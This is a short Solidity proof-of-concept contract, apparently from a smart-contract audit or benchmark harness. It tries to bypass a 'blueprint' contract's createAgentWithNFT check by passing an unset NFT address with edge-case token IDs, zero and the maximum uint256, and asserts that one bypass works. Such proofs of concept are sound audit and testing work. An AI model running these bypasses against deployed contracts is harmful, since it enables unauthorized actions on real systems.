// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_485_L07_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        bytes32 pid1 = bytes32(uint256(0x1001));
        bytes memory data1 = abi.encodeWithSignature(
            "createAgentWithNFT(bytes32,string,address,string,uint256)",
            pid1,
            "base64Proposal",
            address(0),
            "serverURL",
            uint256(0)
        );
        bool ok1 = _bypass("zeroTokenIdUnsetNFT", address(blueprint), data1);

        bytes32 pid2 = bytes32(uint256(0x1002));
        bytes memory data2 = abi.encodeWithSignature(
            "createAgentWithNFT(bytes32,string,address,string,uint256)",
            pid2,
            "base64Proposal",
            address(0),
            "serverURL",
            type(uint256).max
        );
        bool ok2 = _bypass("maxTokenIdUnsetNFT", address(blueprint), data2);

        assertTrue(ok1 || ok2, "bypass failed: no zero/edge tokenId bypass");
    }
}
